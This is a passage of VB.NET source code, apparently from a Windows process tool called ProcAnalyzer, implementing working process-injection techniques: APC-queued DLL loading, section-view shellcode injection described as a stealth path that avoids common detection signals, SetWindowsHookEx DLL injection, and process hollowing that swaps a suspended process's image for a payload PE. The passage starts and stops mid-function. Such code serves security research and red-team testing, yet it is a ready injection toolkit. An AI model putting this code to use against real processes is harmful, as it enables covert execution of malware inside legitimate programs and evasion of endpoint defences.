            PROCESS_QUERY_LIMITED_INFORMATION Or PROCESS_VM_OPERATION Or
            PROCESS_VM_WRITE Or PROCESS_VM_READ
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail("OpenProcess failed.", Marshal.GetLastWin32Error())
        End If

        Dim pathBytes = System.Text.Encoding.Unicode.GetBytes(dllPath & ChrW(0))
        Dim remoteAddr As IntPtr = IntPtr.Zero
        Dim bufferHandedOff As Boolean = False
        Try
            remoteAddr = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(pathBytes.Length),
                                        MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteAddr = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx (RW path buffer) failed.", Marshal.GetLastWin32Error())
            End If

            ' Same WoW64 4-GB truncation guard the shellcode ApcInject uses:
            ' QueueUserAPC on a WoW64 thread interprets its arg as a 32-bit
            ' value, so a high allocation would read as garbage.  Rare in
            ' practice for a small RW buffer, but cheap to check.
            If targetIs32 AndAlso CULng(remoteAddr.ToInt64()) > &HFFFFFFFFUL Then
                Return InjectionResult.Fail(
                    $"Allocated path buffer at 0x{remoteAddr.ToInt64():X} is above 4 GB; unusable as a WoW64 APC argument.")
            End If

            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteAddr, pathBytes, CUInt(pathBytes.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory (path) failed.", Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("APC", $"DLL path buffer @ 0x{remoteAddr.ToInt64():X} ({pathBytes.Length} bytes)", debugAction)

            ' Same filter as ApcInject — skip ntdll-hosted TppWorkers so
            ' the target's thread-pool state stays coherent after the load.
            ' LoadLibraryW itself is safe to call from any thread, but the
            ' bare fact of an APC preempting a TppWorker's alertable wait is
            ' still enough to destabilise its post-wait state machine.
            Dim skippedNtdllTids As Integer = 0
            Dim threadIds As List(Of UInteger) = EnumerateApcCandidateThreads(
                processId, hProcess, targetThreadId, includeThreadPoolWorkers,
                debugAction, "APC DLL", skippedNtdllTids)
            If threadIds.Count = 0 Then
                Return InjectionResult.Fail(
                    If(skippedNtdllTids > 0,
                       $"All {skippedNtdllTids} thread(s) in target are ntdll-hosted (thread-pool workers). Pass includeThreadPoolWorkers:=True to queue anyway — expect target instability.",
                       "No threads found in target process."))
            End If

            Dim queued As Integer = 0
            For Each tid In threadIds
                Dim hThread As IntPtr = OpenThread(THREAD_SET_CONTEXT, False, tid)
                If hThread <> IntPtr.Zero Then
                    If QueueUserAPC(loadLibraryAddr, hThread, New UIntPtr(CULng(remoteAddr.ToInt64()))) <> 0 Then
                        queued += 1
                        AppUtils.DebugLog("APC", $"DLL queued to TID {tid}", debugAction)
                    End If
                    CloseHandle(hThread)
                End If
            Next

            bufferHandedOff = queued > 0
            Return New InjectionResult With {
                .Succeeded = queued > 0,
                .Message = If(queued > 0,
                              $"LoadLibraryW APC queued to {queued}/{threadIds.Count} thread(s). DLL will load when a thread enters alertable wait.",
                              "QueueUserAPC succeeded on 0 threads — target may have no alertable threads.")
            }
        Finally
            If remoteAddr <> IntPtr.Zero AndAlso Not bufferHandedOff Then
                VirtualFreeEx(hProcess, remoteAddr, 0UI, MEM_RELEASE)
            End If
            CloseHandle(hProcess)
        End Try
    End Function

    ' =========================================================================
    ' Section-view shellcode injection
    ' =========================================================================
    ' Stealth alternative to VirtualAllocEx + WriteProcessMemory:  create
    ' a shared section, map it into ourselves as RW, memcpy the payload
    ' locally, then map the same section into the target as RX.  The
    ' target never sees a VirtualAllocEx or WriteProcessMemory call —
    ' from its side, the region just appears as a mapped view.
    '
    ' Detection differences vs. the classic path:
    '   • No PROCESS_VM_WRITE required on the target handle — READ +
    '     OPERATION is enough (we still need CREATE_THREAD to execute).
    '   • No RWX in target — the remote view is RX only; we write via
    '     our own RW mapping and unmap it after.
    '   • The section object shows up in the target's handle table (as
    '     a Section handle we still hold), which is the trade-off.
    Public Function InjectShellcodeViaSection(processId As Integer,
                                               shellcode() As Byte,
                                               Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If shellcode Is Nothing OrElse shellcode.Length = 0 Then
            Return InjectionResult.Fail("Shellcode is null or empty.")
        End If

        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        If targetIs32 <> Not IsCurrentProcess64Bit() Then
            AppUtils.DebugLog(
                $"InjectShellcodeViaSection: target is {(If(targetIs32, "32-bit (WOW64)", "64-bit"))} but host is " &
                $"{(If(IsCurrentProcess64Bit(), "64-bit", "32-bit"))} — shellcode arch must match TARGET, not host.",
                debugAction)
        End If

        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION Or PROCESS_VM_READ
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail("OpenProcess failed.", Marshal.GetLastWin32Error())
        End If

        Dim hSection As IntPtr = IntPtr.Zero
        Dim localView As IntPtr = IntPtr.Zero
        Dim remoteView As IntPtr = IntPtr.Zero
        Dim remoteViewLen As IntPtr = IntPtr.Zero
        Try
            ' NtCreateSection with PAGE_EXECUTE_READWRITE for maximum
            ' flexibility across the local (RW) and remote (RX) mappings.
            ' The maximum protection on the section object caps what any
            ' view can request; RX cannot be granted from a section
            ' created with just PAGE_READWRITE.
            Dim maxSize As Long = shellcode.Length
            Dim status = NtCreateSection(hSection,
                                         SECTION_ALL_ACCESS,
                                         IntPtr.Zero,
                                         maxSize,
                                         PAGE_EXECUTE_READWRITE,
                                         SEC_COMMIT,
                                         IntPtr.Zero)
            If status <> 0 Then
                Return InjectionResult.Fail($"NtCreateSection failed (NTSTATUS 0x{status:X8}).")
            End If

            ' Local RW map — where we drop the payload bytes.  ViewSize
            ' is inout: pass a variable of the desired size, kernel
            ' rounds up to page.
            Dim localViewLen As IntPtr = New IntPtr(shellcode.Length)
            status = NtMapViewOfSection(hSection, GetCurrentProcess(), localView,
                                        UIntPtr.Zero, UIntPtr.Zero, IntPtr.Zero,
                                        localViewLen, ViewShare_2, 0UI, PAGE_READWRITE)
            If status <> 0 Then
                Return InjectionResult.Fail($"NtMapViewOfSection (local) failed (NTSTATUS 0x{status:X8}).")
            End If
            Marshal.Copy(shellcode, 0, localView, shellcode.Length)

            ' Remote RX map — the target sees this as a mapped view of a
            ' section it never asked for.  ViewShare (2) means both
            ' mappings share the same physical pages.
            remoteViewLen = New IntPtr(shellcode.Length)
            status = NtMapViewOfSection(hSection, hProcess, remoteView,
                                        UIntPtr.Zero, UIntPtr.Zero, IntPtr.Zero,
                                        remoteViewLen, ViewShare_2, 0UI, PAGE_EXECUTE_READ)
            If status <> 0 Then
                Return InjectionResult.Fail($"NtMapViewOfSection (remote) failed (NTSTATUS 0x{status:X8}).")
            End If
            AppUtils.DebugLog("Shellcode", $"Section-view @ 0x{remoteView.ToInt64():X} (local write @ 0x{localView.ToInt64():X}, {shellcode.Length} bytes)", debugAction)

            ' Local view no longer needed — unmap now so we don't hold
            ' a dangling RW alias to executable memory in our own space.
            NtUnmapViewOfSection(GetCurrentProcess(), localView)
            localView = IntPtr.Zero

            Dim tid As UInteger = 0
            Dim hThread As IntPtr = CreateRemoteThread(hProcess, IntPtr.Zero, 0UI,
                                                       remoteView, IntPtr.Zero, 0UI, tid)
            If hThread = IntPtr.Zero Then
                Return InjectionResult.Fail("CreateRemoteThread failed.", Marshal.GetLastWin32Error())
            End If
            CloseHandle(hThread)

            Return New InjectionResult With {
                .Succeeded = True,
                .Message = $"Section mapped @ 0x{remoteView.ToInt64():X} in target, thread {tid} started."
            }
        Finally
            If localView <> IntPtr.Zero Then NtUnmapViewOfSection(GetCurrentProcess(), localView)
            ' Remote view stays alive — the running thread is executing
            ' from it.  Unmapping it here would ruin the day for the
            ' running shellcode.  It goes away when the target exits.
            If hSection <> IntPtr.Zero Then CloseHandle(hSection)
            CloseHandle(hProcess)
        End Try
    End Function

    ' =========================================================================
    ' SetWindowsHookEx DLL injection
    ' =========================================================================
    ' Load the payload DLL into ProcAnalyzer, resolve any exported
    ' function to use as the WH_CBT hook procedure, then register that
    ' hook against a single target thread.  On the target's next window-
    ' message operation, user32 loads OUR DLL into the target's address
    ' space to call the hook — DllMain runs at that point.
    '
    ' Constraints:
    '   • Target must have a UI thread (has a message pump).  Console-
    '     only or service processes with no window messaging won't fire
    '     the hook; the call succeeds but nothing loads.  We detect and
    '     report by picking a GUI thread from the target.
    '   • Bitness must match ProcAnalyzer's own bitness (we load the DLL
    '     locally to resolve the hook proc) AND the target's bitness.
    '     Cross-bitness use is not supported here.
    '   • The DLL doesn't have to export anything named specifically; we
    '     try "CBTProc" first, then fall back to ordinal 1.  The hook
    '     proc gets called with CBT parameters on every message — most
    '     "load and do stuff in DllMain" payloads ignore the proc call
    '     and it works out fine.
    Public Function InjectDllViaWindowsHook(processId As Integer,
                                             dllPath As String,
                                             Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If String.IsNullOrWhiteSpace(dllPath) Then Return InjectionResult.Fail("DLL path is null or empty.")
        If Not IO.File.Exists(dllPath) Then Return InjectionResult.Fail($"DLL not found: ""{dllPath}""")

        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim payloadPe = PeInspector.ParsePe(dllPath)
        If payloadPe Is Nothing OrElse Not payloadPe.IsValidPe Then
            Return InjectionResult.Fail($"Invalid PE: {If(payloadPe?.ParseError, "unknown")}")
        End If
        Dim payloadIs64 = payloadPe.IsPe32Plus
        Dim hostIs64 = IsCurrentProcess64Bit()
        If payloadIs64 <> hostIs64 Then
            Return InjectionResult.Fail("SetWindowsHookEx injection requires the DLL bitness to match the ProcAnalyzer host (we load the DLL locally to resolve the hook proc).")
        End If
        If payloadIs64 = targetIs32 Then
            Return InjectionResult.Fail($"DLL bitness ({If(payloadIs64, "x64", "x86")}) does not match target ({If(targetIs32, "x86", "x64")}).")
        End If

        ' DONT_RESOLVE_DLL_REFERENCES loads the module into our address
        ' space without running DllMain or any TLS callbacks — critical,
        ' because we only need GetProcAddress to work here.  Actually
        ' *running* the payload inside ProcAnalyzer is a nasty side
        ' effect (surprise MessageBoxes, hooks installed against us,
        ' etc.).  SetWindowsHookEx only uses this hMod to identify the
        ' DLL for LoadLibrary in the target — where DllMain then runs
        ' normally in the target process, not us.
        Const DONT_RESOLVE_DLL_REFERENCES As UInteger = &H1UI
        Dim hModule As IntPtr = LoadLibraryExW(dllPath, IntPtr.Zero, DONT_RESOLVE_DLL_REFERENCES)
        If hModule = IntPtr.Zero Then
            ' Last-ditch fallback so a DLL with dependency quirks still
            ' has a chance to load — log the fact that DllMain will fire
            ' in us so the operator isn't blindsided.
            hModule = LoadLibraryW(dllPath)
            If hModule <> IntPtr.Zero Then
                AppUtils.DebugLog(
                    "SetWindowsHookEx: DONT_RESOLVE_DLL_REFERENCES load failed, fell back to LoadLibraryW — payload DllMain / TLS callbacks fired in ProcAnalyzer.",
                    debugAction)
            End If
        End If
        If hModule = IntPtr.Zero Then
            Return InjectionResult.Fail("LoadLibrary (local, for GetProcAddress) failed.", Marshal.GetLastWin32Error())
        End If

        ' Try named export first, then ordinal 1.  Ordinal-1 fallback
        ' covers stripped/renamed DLLs that don't export a common hook-
        ' proc name.  GetMsgProc is the natural name for WH_GETMESSAGE,
        ' but any exported function address works — SetWindowsHookEx
        ' doesn't validate the signature.
        Dim hookProc As IntPtr = GetProcAddress(hModule, "GetMsgProc")
        If hookProc = IntPtr.Zero Then hookProc = GetProcAddress(hModule, "CBTProc")
        If hookProc = IntPtr.Zero Then hookProc = GetProcAddress(hModule, "HookProc")
        If hookProc = IntPtr.Zero Then hookProc = GetProcAddressOrdinal(hModule, 1)
        If hookProc = IntPtr.Zero Then
            FreeLibrary(hModule)
            Return InjectionResult.Fail("DLL exports no ""GetMsgProc"", ""CBTProc"", ""HookProc"", and no ordinal 1 — cannot register as a hook procedure.")
        End If

        ' AppContainer / packaged-UWP targets are the single most common
        ' reason a hook installs cleanly but no DLL ever appears in the
        ' target: the AppContainer sandbox restricts which paths a
        ' process is allowed to load DLLs from, and arbitrary user
        ' paths (Downloads, source repos, Desktop) are not on that
        ' list.  Bail up front with an actionable message instead of
        ' making the operator wait for the 2-second poll to time out
        ' on something that was never going to work.
        Dim sandbox = ProcessSecurityInfo.GetSandboxLabel(processId)
        If Not String.IsNullOrEmpty(sandbox) AndAlso sandbox.StartsWith("AppContainer") Then
            FreeLibrary(hModule)
            Return InjectionResult.Fail(
                $"Target is {sandbox} — SetWindowsHookEx-based injection can install the hook but the AppContainer sandbox will refuse to LoadLibrary the DLL from a user path. Try a classic Win32 target (mspaint.exe, calc.exe from Server SKU, or a self-built test app).")
        End If

        ' Enumerate every GUI-capable thread of the target.  A single
        ' snapshot is unreliable — the "active" thread in
        ' GetGUIThreadInfo might not be the same thread that runs the
        ' primary message pump, and a hook on the wrong thread never
        ' fires.  Installing the hook on every candidate + posting
        ' WM_NULL to each covers the case where the actual pump lives
        ' on a thread we'd have otherwise missed.
        Dim guiThreads = CollectGuiThreads(processId)
        If guiThreads.Count = 0 Then
            FreeLibrary(hModule)
            Return InjectionResult.Fail("Target has no threads GetGUIThreadInfo can identify — SetWindowsHookEx has nothing to attach to (console-only or headless service?).")
        End If

        ' WH_GETMESSAGE fires on EVERY message the target pumps —
        ' including the WM_NULL we're about to post — so the hook
        ' chain walks immediately and the DLL loads inside the target
        ' within a message-loop iteration.  WH_CBT would only fire on
        ' window create / activate / focus events, which a background
        ' idle Notepad doesn't spontaneously produce.
        '
        ' We try candidate threads one at a time rather than installing
        ' on all of them at once.  Every hook-chain walk INVOKES the
        ' hook proc, and the hook proc address we pass is a user
        ' export of the payload DLL — for payloads that do observable
        ' work in that function (MessageBox, etc.), installing on all
        ' 12 threads at once produces one call per message per thread.
        ' Sequential try + fast poll + immediate-unhook-on-load caps
        ' the noise at one hook fire per attempt in the best case.
        Const WH_GETMESSAGE As Integer = 3
        Const PerThreadTimeoutMs As Integer = 400
        Const PollIntervalMs As Integer = 10

        Dim dllName = IO.Path.GetFileName(dllPath)
        Dim tried As New List(Of UInteger)
        Dim postedOk As New List(Of UInteger)

        For Each tid In guiThreads
            Dim hHook As IntPtr = SetWindowsHookExW(WH_GETMESSAGE, hookProc, hModule, tid)
            If hHook = IntPtr.Zero Then Continue For
            tried.Add(tid)

            ' PostThreadMessage returns FALSE if the thread has no
            ' message queue (never called user32 in a way that would
            ' create one).  Those threads can't drive the hook chain.
            Dim posted = PostThreadMessage(tid, 0UI, IntPtr.Zero, IntPtr.Zero)
            If posted Then postedOk.Add(tid)

            Dim loaded = WaitForModuleInTarget(processId, dllName,
                                               timeoutMs:=PerThreadTimeoutMs,
                                               pollMs:=PollIntervalMs)
            UnhookWindowsHookEx(hHook)

            If loaded Then
                AppUtils.DebugLog(
                    $"WH_GETMESSAGE hook succeeded on TID {tid} (tried {tried.Count} thread(s) total)",
                    debugAction)
                Return New InjectionResult With {
                    .Succeeded = True,
                    .Message = $"{dllName} loaded into target via WH_GETMESSAGE hook on TID {tid}."
                }
            End If
        Next

        FreeLibrary(hModule)

        If tried.Count = 0 Then
            Return InjectionResult.Fail("SetWindowsHookExW failed on every candidate thread.",
                                        Marshal.GetLastWin32Error())
        End If

        Dim postDiag = If(postedOk.Count = 0,
                          "no thread accepted WM_NULL (no message queue)",
                          $"{postedOk.Count}/{tried.Count} accepted WM_NULL")
        Return New InjectionResult With {
            .Succeeded = False,
            .Message = $"Tried WH_GETMESSAGE hooks on {tried.Count} thread(s); {postDiag}; {dllName} never appeared in the target's module list. Possible causes: target's mitigations (BinarySignature / ImageLoad restrictions), DLL bitness mismatch, or the target has no thread actually pumping messages. Try nudging the target's window (click / focus) and retry."
        }
    End Function

    ' Poll ProcessModuleSnapshot for the given file name in the target
    ' every pollMs up to timeoutMs.  Returns True on first sighting,
    ' False on timeout.  Case-insensitive filename compare so
    ' "kernel32.dll" matches "KERNEL32.DLL".
    Private Function WaitForModuleInTarget(pid As Integer,
                                            moduleName As String,
                                            timeoutMs As Integer,
                                            Optional pollMs As Integer = 50) As Boolean
        Dim deadline = Environment.TickCount + timeoutMs
        Do
            Try
                For Each m In ProcessModuleSnapshot.Enumerate(pid)
                    If String.Equals(m.Name, moduleName, StringComparison.OrdinalIgnoreCase) Then Return True
                Next
            Catch
            End Try
            If Environment.TickCount >= deadline Then Return False
            System.Threading.Thread.Sleep(pollMs)
        Loop
    End Function

    ' Section-injection helpers  ─────────────────────────────────────────
    Private Const SECTION_ALL_ACCESS As UInteger = &HF001FUI
    Private Const SEC_COMMIT As UInteger = &H8000000UI
    Private Const ViewShare_2 As Integer = 2   ' SECTION_INHERIT.ViewShare

    <DllImport("ntdll.dll")>
    Private Function NtCreateSection(ByRef SectionHandle As IntPtr,
                                     DesiredAccess As UInteger,
                                     ObjectAttributes As IntPtr,
                                     ByRef MaximumSize As Long,
                                     SectionPageProtection As UInteger,
                                     AllocationAttributes As UInteger,
                                     FileHandle As IntPtr) As Integer
    End Function

    <DllImport("ntdll.dll")>
    Private Function NtMapViewOfSection(SectionHandle As IntPtr,
                                        ProcessHandle As IntPtr,
                                        ByRef BaseAddress As IntPtr,
                                        ZeroBits As UIntPtr,
                                        CommitSize As UIntPtr,
                                        SectionOffset As IntPtr,
                                        ByRef ViewSize As IntPtr,
                                        InheritDisposition As Integer,
                                        AllocationType As UInteger,
                                        Win32Protect As UInteger) As Integer
    End Function

    ' NtUnmapViewOfSection is already declared earlier in this file as
    ' (hProcess, lpBaseAddress); reusing that declaration.

    <DllImport("kernel32.dll")>
    Private Function GetCurrentProcess() As IntPtr
    End Function

    ' Hook-injection helpers  ────────────────────────────────────────────
    <DllImport("kernel32.dll", CharSet:=CharSet.Unicode, SetLastError:=True)>
    Private Function LoadLibraryW(lpLibFileName As String) As IntPtr
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function FreeLibrary(hModule As IntPtr) As Boolean
    End Function

    <DllImport("user32.dll", EntryPoint:="SetWindowsHookExW", SetLastError:=True)>
    Private Function SetWindowsHookExW(idHook As Integer, lpfn As IntPtr, hMod As IntPtr, dwThreadId As UInteger) As IntPtr
    End Function

    <DllImport("user32.dll", SetLastError:=True)>
    Private Function UnhookWindowsHookEx(hhk As IntPtr) As Boolean
    End Function

    ' PostThreadMessage is already declared earlier in this file with
    ' the same signature; reusing that declaration.

    <StructLayout(LayoutKind.Sequential)>
    Private Structure GUITHREADINFO
        Public cbSize As UInteger
        Public flags As UInteger
        Public hwndActive As IntPtr
        Public hwndFocus As IntPtr
        Public hwndCapture As IntPtr
        Public hwndMenuOwner As IntPtr
        Public hwndMoveSize As IntPtr
        Public hwndCaret As IntPtr
        Public rcCaret_left As Integer
        Public rcCaret_top As Integer
        Public rcCaret_right As Integer
        Public rcCaret_bottom As Integer
    End Structure

    <DllImport("user32.dll", SetLastError:=True)>
    Private Function GetGUIThreadInfo(idThread As UInteger, ByRef lpgui As GUITHREADINFO) As Boolean
    End Function

    ' LoadLibraryExW with DONT_RESOLVE_DLL_REFERENCES lets us map the
    ' payload for GetProcAddress without running its DllMain / TLS in
    ' ProcAnalyzer.  Kept separate from the plain LoadLibraryW declared
    ' further up so both signatures stay explicit.
    <DllImport("kernel32.dll", CharSet:=CharSet.Unicode, SetLastError:=True)>
    Private Function LoadLibraryExW(lpLibFileName As String, hFile As IntPtr, dwFlags As UInteger) As IntPtr
    End Function

    ' Enumerate every thread of the target that GetGUIThreadInfo
    ' identifies as GUI-capable.
    '
    ' The obvious "EnumWindows + GetWindowThreadProcessId" approach
    ' looks right but is wrong for modern UWP-hosted apps: Notepad,
    ' Calculator, Terminal etc. run inside ApplicationFrameHost.exe,
    ' so top-level windows report ApplicationFrameHost's PID, not the
    ' target's.  Iterating target-owned threads via Toolhelp32 and
    ' asking GetGUIThreadInfo per-thread sidesteps that entirely —
    ' GetGUIThreadInfo works system-wide on any TID.
    '
    ' Returns every candidate so the caller can install a hook on each
    ' — a single-thread install misses when the picked thread isn't
    ' the actual message-pump thread.  If none are visibly GUI, we
    ' still include the first thread of the target as a last-resort
    ' candidate.
    Private Function CollectGuiThreads(pid As Integer) As List(Of UInteger)
        Dim gui As New List(Of UInteger)
        Dim firstInTarget As UInteger = 0UI

        Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0UI)
        If snap = New IntPtr(-1) Then Return gui
        Try
            Dim te As New THREADENTRY32()
            te.dwSize = CUInt(Marshal.SizeOf(te))
            If Not Thread32First(snap, te) Then Return gui

            Do
                If te.th32OwnerProcessID = CUInt(pid) Then
                    If firstInTarget = 0UI Then firstInTarget = te.th32ThreadID
                    Dim gti As New GUITHREADINFO()
                    gti.cbSize = CUInt(Marshal.SizeOf(Of GUITHREADINFO)())
                    If GetGUIThreadInfo(te.th32ThreadID, gti) Then
                        gui.Add(te.th32ThreadID)
                    End If
                End If
            Loop While Thread32Next(snap, te)
        Finally
            CloseHandle(snap)
        End Try

        If gui.Count = 0 AndAlso firstInTarget <> 0UI Then gui.Add(firstInTarget)
        Return gui
    End Function

    ' GetProcAddress via ordinal.  A small integer in the low 16 bits
    ' with the high bits zero is a MAKEINTRESOURCE, which GetProcAddress
    ' interprets as an ordinal lookup.  Distinct P/Invoke managed name
    ' (GetProcAddressByOrdinal) so it doesn't collide with the existing
    ' string-taking GetProcAddress declaration further up the file —
    ' VB.NET doesn't cleanly allow two Private DllImport methods of the
    ' same managed name in the same module.
    Private Function GetProcAddressOrdinal(hModule As IntPtr, ordinal As UShort) As IntPtr
        Return GetProcAddressByOrdinal(hModule, New IntPtr(CInt(ordinal)))
    End Function

    <DllImport("kernel32.dll", EntryPoint:="GetProcAddress", SetLastError:=True)>
    Private Function GetProcAddressByOrdinal(hModule As IntPtr, procName As IntPtr) As IntPtr
    End Function

    ' =========================================================================
    ' Process hollowing (#14)
    ' =========================================================================
    ' Creates targetExePath as a suspended process, unmaps its original image,
    ' maps the payloadPePath PE into that address space, fixes relocations,
    ' updates the PEB ImageBaseAddress, and resumes execution at the payload EP.
    Public Function HollowProcess(targetExePath As String,
                                   payloadPePath As String,
                                   Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If Not IO.File.Exists(targetExePath) Then
            Return InjectionResult.Fail($"Target EXE not found: {targetExePath}")
        End If
        If Not IO.File.Exists(payloadPePath) Then
            Return InjectionResult.Fail($"Payload PE not found: {payloadPePath}")
        End If

        ' Parse payload PE (disk) via existing PeInspector
        Dim pe = PeInspector.ParsePe(payloadPePath)
        If Not pe.IsValidPe Then
            Return InjectionResult.Fail($"Payload is not a valid PE: {pe.ParseError}")
        End If
        If pe.IsPe32Plus AndAlso Not IsCurrentProcess64Bit() Then
            Return InjectionResult.Fail("Cannot hollow a 64-bit payload from a 32-bit host.")
        End If

        Dim si As New STARTUPINFO_LOCAL() With {.cb = CUInt(System.Runtime.InteropServices.Marshal.SizeOf(GetType(STARTUPINFO_LOCAL)))}
        Dim pi As New PROCESS_INFORMATION_LOCAL()

        If Not CreateProcessLocal(targetExePath, Nothing, IntPtr.Zero, IntPtr.Zero,
                                  False, CREATE_SUSPENDED, IntPtr.Zero, Nothing, si, pi) Then
            Return InjectionResult.Fail("CreateProcess (suspended) failed.", Marshal.GetLastWin32Error())
        End If
        AppUtils.DebugLog("Hollow", $"Target process created (PID {pi.dwProcessId}, TID {pi.dwThreadId}) — suspended", debugAction)

        Dim hollowDone As Boolean = False
        Try
            Dim hProcess As IntPtr = pi.hProcess
            Dim hThread As IntPtr = pi.hThread

            ' ── Arch match: payload bitness must equal target bitness ────────
            ' Mismatched bitness silently corrupts: an x64 payload's preferred base
            ' (~0x140000000) is unreachable in a WOW64 process, and an x86 payload's
            ' entry point in a 64-bit target puts EIP-shaped values into an RIP the
            ' CPU decodes as x64.  Fail loudly instead of leaving the suspended
            ' target in a wedged half-hollowed state.
            Dim targetIs32 As Boolean = False
            IsWow64Process(hProcess, targetIs32)
            Dim payloadIs64 As Boolean = pe.IsPe32Plus
            If payloadIs64 AndAlso targetIs32 Then
                Return InjectionResult.Fail("Arch mismatch: 64-bit payload into 32-bit (WOW64) target — pick a 64-bit target or a 32-bit payload.")
            End If
            If Not payloadIs64 AndAlso Not targetIs32 Then
                Return InjectionResult.Fail("Arch mismatch: 32-bit payload into 64-bit target — pick a 32-bit target or a 64-bit payload.")
            End If

            ' ── Get PEB base address via NtQueryInformationProcess ────────────
            Dim pbi As New PROCESS_BASIC_INFO()
            Dim retLen As UInteger = 0
            Dim ntStat As Integer = NtQueryInformationProcess_Local(
                hProcess, ProcessBasicInformation_Class, pbi,
                CUInt(System.Runtime.InteropServices.Marshal.SizeOf(pbi)), retLen)
            If ntStat <> 0 Then
                Return InjectionResult.Fail($"NtQueryInformationProcess(ProcessBasicInformation) failed: NTSTATUS 0x{ntStat:X8}")
            End If
            Dim pebBase As IntPtr = pbi.PebBaseAddress
            If pebBase = IntPtr.Zero Then
                Return InjectionResult.Fail("Could not obtain PEB base address (NtQIP returned STATUS_SUCCESS but PebBaseAddress is zero).")
            End If
            AppUtils.DebugLog("Hollow", $"PEB base = 0x{pebBase.ToInt64():X}", debugAction)

            ' ── Read current ImageBaseAddress from PEB ────────────────────────
            Dim bytesRead As Integer = 0
            Dim currentImageBase As Long
            Dim peb32Base As IntPtr = IntPtr.Zero   ' 32-bit PEB address (WOW64 path only)

            If targetIs32 Then
                ' NtQIP class 0 from a 64-bit caller returns the 64-bit PEB, whose ImageBase
                ' is ntdll64, not the app.  Use class 26 to get the real 32-bit PEB.
                Dim w64RetLen As UInteger = 0
                Dim w64Stat As Integer = NtQueryInformationProcess_Wow64Peb(
                    hProcess, ProcessWow64Information_Class, peb32Base,
                    CUInt(IntPtr.Size), w64RetLen)
                If w64Stat <> 0 OrElse peb32Base = IntPtr.Zero Then
                    Return InjectionResult.Fail($"Could not obtain 32-bit PEB address (NTSTATUS 0x{w64Stat:X8}).")
                End If
                AppUtils.DebugLog("Hollow", $"32-bit PEB base = 0x{peb32Base.ToInt64():X}", debugAction)
                Dim ibBytes32(3) As Byte
                Rpm(hProcess, New IntPtr(peb32Base.ToInt64() + PEB_IMAGEBASE_OFFSET_X86), ibBytes32, 4, bytesRead)
                currentImageBase = CLng(BitConverter.ToUInt32(ibBytes32, 0))
            Else
                Dim ibBytes(7) As Byte
                Rpm(hProcess, New IntPtr(pebBase.ToInt64() + PEB_IMAGEBASE_OFFSET_X64), ibBytes, 8, bytesRead)
                currentImageBase = BitConverter.ToInt64(ibBytes, 0)
            End If
            AppUtils.DebugLog("Hollow", $"Target image base = 0x{currentImageBase:X}", debugAction)

            ' ── Unmap the original image ──────────────────────────────────────
            Dim ntStatus As Integer = NtUnmapViewOfSection(hProcess, New IntPtr(currentImageBase))
            If ntStatus <> 0 Then
                AppUtils.DebugLog("Hollow", $"NtUnmapViewOfSection returned 0x{ntStatus:X} — continuing", debugAction)
            End If

            ' ── Allocate space for payload at its preferred base ──────────────
            Dim preferredBase As Long = CLng(pe.OptionalHeader.ImageBase)
            Dim imageSize As UInteger = pe.OptionalHeader.SizeOfImage

            Dim remoteBase As IntPtr = VirtualAllocEx(hProcess, New IntPtr(preferredBase),
                                                       imageSize, MEM_COMMIT Or MEM_RESERVE,
                                                       PAGE_EXECUTE_READWRITE)
            If remoteBase = IntPtr.Zero Then
                ' Try without preferred base
                remoteBase = VirtualAllocEx(hProcess, IntPtr.Zero, imageSize,
                                            MEM_COMMIT Or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
            End If
            If remoteBase = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx for payload failed.", Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Hollow", $"Payload allocated at 0x{remoteBase.ToInt64():X} (size 0x{imageSize:X})", debugAction)

            Dim data() As Byte = pe.FileBytes
            Dim writtenU As UInteger = 0

            ' ── Write headers ─────────────────────────────────────────────────
            ' Reject malformed PEs with SizeOfHeaders <= 0 or > file size, which
            ' would either allocate a 0-length header buffer (silent data loss) or
            ' throw ArgumentException inside Buffer.BlockCopy — caught by the outer
            ' Catch, which then terminates the freshly-created suspended target.
            Dim headerSize As Integer = CInt(pe.OptionalHeader.SizeOfHeaders)
            If headerSize <= 0 OrElse headerSize > data.Length Then
                Return InjectionResult.Fail($"Malformed payload: SizeOfHeaders=0x{headerSize:X} out of range [1, 0x{data.Length:X}].")
            End If
            Dim headers(headerSize - 1) As Byte
            System.Buffer.BlockCopy(data, 0, headers, 0, headerSize)
            WriteProcessMemory(hProcess, remoteBase, headers, CUInt(headerSize), writtenU)

            ' ── Write sections ────────────────────────────────────────────────
            For Each sec In pe.Sections
                If sec.SizeOfRawData = 0 Then Continue For
                ' Validate PointerToRawData + SizeOfRawData against the file byte
                ' array so a corrupted section header can't overrun the buffer.
                Dim rawPtr As Long = CLng(sec.PointerToRawData)
                Dim rawSize As Long = CLng(sec.SizeOfRawData)
                If rawPtr < 0 OrElse rawSize < 0 OrElse rawPtr + rawSize > data.Length Then
                    Return InjectionResult.Fail(
                        $"Malformed payload: section '{sec.Name}' PointerToRawData=0x{rawPtr:X}+SizeOfRawData=0x{rawSize:X} exceeds file size 0x{data.Length:X}.")
                End If
                Dim secData(CInt(rawSize) - 1) As Byte
                System.Buffer.BlockCopy(data, CInt(rawPtr), secData, 0, CInt(rawSize))
                Dim secDest As New IntPtr(remoteBase.ToInt64() + CLng(sec.VirtualAddress))
                WriteProcessMemory(hProcess, secDest, secData, sec.SizeOfRawData, writtenU)
